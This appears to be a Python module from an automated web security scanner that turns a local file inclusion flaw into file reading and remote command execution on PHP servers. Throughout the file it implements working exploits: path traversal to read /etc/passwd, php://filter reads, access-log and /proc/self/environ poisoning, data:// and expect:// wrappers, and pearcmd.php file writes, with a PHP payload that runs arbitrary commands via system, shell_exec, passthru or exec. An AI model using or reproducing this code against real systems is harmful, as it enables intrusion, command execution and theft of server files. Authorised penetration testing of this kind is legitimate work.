"""Local file inclusion -> file read and code execution with proof oracles.

Detection only answers "does an include primitive exist".  This module carries
the same primitive to access and proves it:

* **read**  -- pull a file back through plain traversal or a base64 filter and
  require a file-shaped signature / decoded content baseline;
* **rce**   -- poison an access log (User-Agent), abuse ``data://``,
  ``pearcmd.php`` or ``expect://`` and require a *runtime-assembled* marker in
  the response.  The marker never appears verbatim in the payload, so echoed
  input cannot fake execution.
"""

from __future__ import annotations

import base64
import binascii
import re
import secrets
import string
from typing import Dict, List, Optional, Tuple
from urllib.parse import quote

import requests

from tools.http_client import build_url
from tools.log_utils import get_logger
from tools.settings import settings
from tools.verification_oracle import ConfidenceVoter

logger = get_logger("lfi_rce")

LOG_PATHS = [
    "/var/log/apache2/access.log",
    "/var/log/apache/access.log",
    "/var/log/nginx/access.log",
    "/var/log/httpd/access.log",
    "/var/log/httpd/access_log",
    "/usr/local/apache/logs/access_log",
]

PEARCMD_PATHS = [
    "/usr/local/lib/php/pearcmd.php",
    "/usr/share/php/pearcmd.php",
    "/usr/share/php/PEAR/pearcmd.php",
]

ENVIRON_PATHS = ["/proc/self/environ"]

TRAVERSAL_DEPTHS = (0, 3, 6, 9)

_B64_BLOB = re.compile(r"[A-Za-z0-9+/]{16,}={0,2}")
_ERROR_RE = re.compile(
    r"failed to open|no such file|not found|warning:|fatal error|parse error|"
    r"stack trace|exception|permission denied",
    re.I,
)
_HTML_RE = re.compile(r"^\s*(?:<!doctype|<html|<head|<body)", re.I)
_MARKER_END_CAP = 2000


def _new_tag() -> str:
    return secrets.token_hex(3)


def _path_variants(path: str) -> List[str]:
    variants = []
    stripped = path.lstrip("/")
    for depth in TRAVERSAL_DEPTHS:
        candidate = path if depth == 0 else ("../" * depth) + stripped
        if candidate not in variants:
            variants.append(candidate)
    return variants


def _php_payload(exec_cmd: str = "") -> Tuple[str, str, str]:
    tag = _new_tag()
    start = "AIMY_S_" + tag
    end = "AIMY_E_" + tag
    code = "<?php echo 'AIMY_S_'.'%s';" % tag
    if exec_cmd:
        blob = base64.b64encode(exec_cmd.encode()).decode()
        code += (
            " $aimy_c=base64_decode('%s');"
            " if(function_exists('system')){system($aimy_c);}"
            " elseif(function_exists('shell_exec')){echo shell_exec($aimy_c);}"
            " elseif(function_exists('passthru')){passthru($aimy_c);}"
            " elseif(function_exists('exec')){exec($aimy_c,$aimy_o);echo implode(\"\\n\",$aimy_o);}"
        ) % blob
    code += " echo 'AIMY_E_'.'%s'; ?>" % tag
    return tag, code, start + "|" + end


def _extract_between(text: str, start: str, end: str) -> Optional[str]:
    if start not in text:
        return None
    if end not in text:
        return ""
    inner = text.split(start, 1)[1].split(end, 1)[0]
    return inner.strip()[:_MARKER_END_CAP]


def _probe_includes(
    url: str,
    param: str,
    sess: requests.Session,
    timeout: float,
    candidates: List[str],
    tag: str,
    headers: Optional[Dict[str, str]] = None,
) -> Optional[Dict]:
    start = "AIMY_S_" + tag
    end = "AIMY_E_" + tag
    for candidate in candidates:
        try:
            resp = sess.get(
                build_url(url, param, candidate),
                timeout=timeout,
                headers=headers,
            )
        except Exception as exc:
            logger.debug("lfi include %s failed: %s", candidate[:40], exc)
            continue
        output = _extract_between(resp.text or "", start, end)
        if output is not None:
            return {
                "payload": candidate,
                "marker": start,
                "command_output": output,
                "status": resp.status_code,
            }
    return None


def _signature_for(path: str, text: str) -> Optional[str]:
    low = path.lower()
    if "passwd" in low:
        match = re.search(r"root:[^:\r\n]*:0:0:[^\r\n]*", text)
        if match:
            return match.group(0)[:120]
    if "win.ini" in low:
        match = re.search(r"\[(?:fonts|extensions|mail|mci extensions)\]", text, re.I)
        if match:
            return match.group(0)
    if "environ" in low:
        if re.search(r"(?:^|\x00)(?:PATH|DOCUMENT_ROOT|HTTP_USER_AGENT)=", text):
            return "environ"
    return None


def _b64_decoded_blobs(text: str) -> List[str]:
    found: List[str] = []
    for match in _B64_BLOB.finditer(text or ""):
        blob = match.group(0)
        if len(blob) % 4:
            blob = blob + "=" * (4 - len(blob) % 4)
        try:
            raw = base64.b64decode(blob, validate=True)
            decoded = raw.decode("utf-8", errors="strict")
        except (binascii.Error, ValueError, UnicodeDecodeError):
            continue
        if decoded and decoded not in found:
            found.append(decoded)
    return found


def _printable_ratio(text: str) -> float:
    if not text:
        return 0.0
    printable = sum(1 for ch in text if ch in string.printable or ch in "\r\n\t")
    return printable / len(text)


def _looks_like_file(text: str, path: str) -> bool:
    if not text or len(text) < 8 or len(text) > 200000:
        return False
    if _ERROR_RE.search(text[:400]) or _HTML_RE.search(text[:200]):
        return False
    if path in text and len(text) < len(path) + 12:
        return False
    return _printable_ratio(text) >= 0.9


def read_file(
    url: str,
    param: str,
    path: str = "/etc/passwd",
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
) -> Dict:
    sess = sess or requests.Session()
    result: Dict[str, object] = {
        "vulnerable": False,
        "path": path,
        "technique": None,
        "payload": None,
        "content": "",
        "signature": None,
        "confidence_score": 0.0,
    }
    variants = _path_variants(path)

    for variant in variants:
        try:
            resp = sess.get(build_url(url, param, variant), timeout=timeout)
        except Exception as exc:
            logger.debug("lfi read %s failed: %s", variant[:40], exc)
            continue
        text = resp.text or ""
        sig = _signature_for(path, text)
        if sig:
            idx = text.find(sig)
            excerpt = text[max(0, idx - 60) : idx + 200]
            result.update(
                {
                    "vulnerable": True,
                    "technique": "traversal",
                    "payload": variant,
                    "content": excerpt,
                    "signature": sig,
                    "confidence_score": 0.95,
                }
            )
            return result

    probe = "/aimy_missing_%s" % secrets.token_hex(4)
    base_blobs: List[str] = []
    wrapper = "php://filter/convert.base64-encode/resource="
    try:
        base_resp = sess.get(build_url(url, param, wrapper + probe), timeout=timeout)
        base_blobs = _b64_decoded_blobs(base_resp.text or "")
    except Exception as exc:
        logger.debug("lfi read baseline failed: %s", exc)

    for variant in variants:
        for prefix in (wrapper, "php://filter/read=convert.base64-encode/resource="):
            payload = prefix + variant
            try:
                resp = sess.get(build_url(url, param, payload), timeout=timeout)
            except Exception as exc:
                logger.debug("lfi filter %s failed: %s", variant[:30], exc)
                continue
            decoded_items = _b64_decoded_blobs(resp.text or "")
            for decoded in decoded_items:
                sig = _signature_for(path, decoded)
                if sig:
                    result.update(
                        {
                            "vulnerable": True,
                            "technique": "php_filter_base64",
                            "payload": payload,
                            "content": decoded[:500],
                            "signature": sig,
                            "confidence_score": 0.95,
                        }
                    )
                    return result
                if (
                    decoded not in base_blobs
                    and _looks_like_file(decoded, path)
                    and len(decoded.strip()) >= 8
                ):
                    result.update(
                        {
                            "vulnerable": True,
                            "technique": "php_filter_base64",
                            "payload": payload,
                            "content": decoded[:500],
                            "signature": None,
                            "confidence_score": 0.65,
                        }
                    )
                    return result
    return result


def try_log_poison(
    url: str,
    param: str,
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
    exec_cmd: str = "",
) -> Optional[Dict]:
    sess = sess or requests.Session()
    tag, code, _ = _php_payload(exec_cmd)
    headers = {"User-Agent": code, "Referer": code}
    try:
        sess.get(url, headers=headers, timeout=timeout)
    except Exception as exc:
        logger.debug("lfi log poison request failed: %s", exc)

    candidates: List[str] = []
    for log_path in LOG_PATHS:
        for variant in _path_variants(log_path):
            if variant not in candidates:
                candidates.append(variant)
    hit = _probe_includes(url, param, sess, timeout, candidates, tag)
    if hit:
        hit["technique"] = "log_poison"
    return hit


def try_proc_environ(
    url: str,
    param: str,
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
    exec_cmd: str = "",
) -> Optional[Dict]:
    sess = sess or requests.Session()
    tag, code, _ = _php_payload(exec_cmd)
    headers = {"User-Agent": code, "Referer": code}
    candidates = []
    for env_path in ENVIRON_PATHS:
        candidates.extend(_path_variants(env_path))
    hit = _probe_includes(url, param, sess, timeout, candidates, tag, headers=headers)
    if hit:
        hit["technique"] = "proc_environ"
    return hit


def try_data_wrapper(
    url: str,
    param: str,
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
    exec_cmd: str = "",
) -> Optional[Dict]:
    sess = sess or requests.Session()
    tag, code, _ = _php_payload(exec_cmd)
    encoded = base64.b64encode(code.encode()).decode()
    payloads = [
        "data://text/plain;base64," + encoded,
        "data://text/plain," + code,
    ]
    hit = _probe_includes(url, param, sess, timeout, payloads, tag)
    if hit:
        hit["technique"] = "data_wrapper"
    return hit


def try_expect(
    url: str,
    param: str,
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
    exec_cmd: str = "",
) -> Optional[Dict]:
    sess = sess or requests.Session()
    tag = _new_tag()
    start = "AIMY_S_" + tag
    probe_payload = "expect://printf AIMY_S_%%s %s" % tag
    try:
        resp = sess.get(build_url(url, param, probe_payload), timeout=timeout)
    except Exception as exc:
        logger.debug("lfi expect probe failed: %s", exc)
        return None
    if start not in (resp.text or ""):
        return None
    output = ""
    payload = probe_payload
    if exec_cmd:
        cmd_payload = "expect://" + exec_cmd
        try:
            resp2 = sess.get(build_url(url, param, cmd_payload), timeout=timeout)
            body = (resp2.text or "").strip()
            if body and cmd_payload not in body:
                output = body[:500]
                payload = cmd_payload
        except Exception as exc:
            logger.debug("lfi expect command failed: %s", exc)
    return {
        "technique": "expect_wrapper",
        "payload": payload,
        "marker": start,
        "command_output": output,
        "status": resp.status_code,
    }


def try_pearcmd(
    url: str,
    param: str,
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
    exec_cmd: str = "",
) -> Optional[Dict]:
    sess = sess or requests.Session()
    tag, code, _ = _php_payload(exec_cmd)
    target = "/tmp/aimy_%s.php" % tag
    root = "/" + code
    extra = "+config-create+%s+%s" % (quote(root, safe=""), quote(target, safe=""))
    includes = [target, target[:-4]]
    includes += ["../" * depth + target.lstrip("/") for depth in (3, 6)]
    for pear in PEARCMD_PATHS:
        for variant in _path_variants(pear):
            exploit_url = build_url(url, param, variant) + "&" + extra
            try:
                sess.get(exploit_url, timeout=timeout)
            except Exception as exc:
                logger.debug("lfi pearcmd %s failed: %s", variant, exc)
                continue
            hit = _probe_includes(url, param, sess, timeout, includes, tag)
            if hit:
                hit["technique"] = "pearcmd"
                return hit
    return None


_RCE_TECHNIQUES = {
    "log": try_log_poison,
    "environ": try_proc_environ,
    "data": try_data_wrapper,
    "pearcmd": try_pearcmd,
    "expect": try_expect,
}
_RCE_ORDER = ["log", "data", "pearcmd", "expect", "environ"]


def check(
    url: str,
    param: str = "file",
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
    mode: str = "auto",
    path: str = "/etc/passwd",
    exec_cmd: str = "",
) -> Dict:
    if sess is None:
        sess = requests.Session()
        sess.verify = settings.verify_ssl

    out: Dict[str, object] = {
        "vulnerable": False,
        "rce": False,
        "mode": mode,
        "path": path,
        "steps": [],
        "evidence": [],
    }
    voter = ConfidenceVoter()

    want_read = mode in ("auto", "read")
    if mode == "auto" or mode == "rce":
        rce_order = list(_RCE_ORDER)
    elif mode in _RCE_TECHNIQUES:
        rce_order = [mode]
    else:
        rce_order = []
        want_read = mode == "read"

    if want_read:
        read_res = read_file(url, param, path, sess=sess, timeout=timeout)
        out["steps"].append({"technique": "read", "success": bool(read_res.get("vulnerable"))})
        if read_res.get("vulnerable"):
            out["read"] = read_res
            out["vulnerable"] = True
            voter.add_vote(
                "lfi_read_%s" % read_res.get("technique"),
                float(read_res.get("confidence_score") or 0.8),
            )
            out["evidence"].append(
                "lfi read: %s %s" % (read_res.get("technique"), str(read_res.get("payload"))[:50])
            )

    for tech in rce_order:
        fn = _RCE_TECHNIQUES[tech]
        hit = fn(url, param, sess=sess, timeout=timeout, exec_cmd=exec_cmd)
        out["steps"].append({"technique": tech, "success": bool(hit)})
        if hit:
            out["rce"] = True
            out["vulnerable"] = True
            out["technique"] = hit.get("technique", tech)
            out["payload"] = hit.get("payload")
            out["marker"] = hit.get("marker")
            out["command_output"] = hit.get("command_output", "")
            out["rce_detail"] = hit
            voter.add_vote("lfi_rce_%s" % tech, 0.95)
            out["evidence"].append(
                "lfi rce: %s marker=%s payload=%s"
                % (out["technique"], hit.get("marker"), str(hit.get("payload"))[:80])
            )
            break

    out["confidence_score"] = round(voter.score, 2)
    out["confidence"] = voter.level.value
    out["confidence_votes"] = voter.evidence()
    return out


__all__ = [
    "LOG_PATHS",
    "PEARCMD_PATHS",
    "read_file",
    "try_log_poison",
    "try_proc_environ",
    "try_data_wrapper",
    "try_pearcmd",
    "try_expect",
    "check",
]
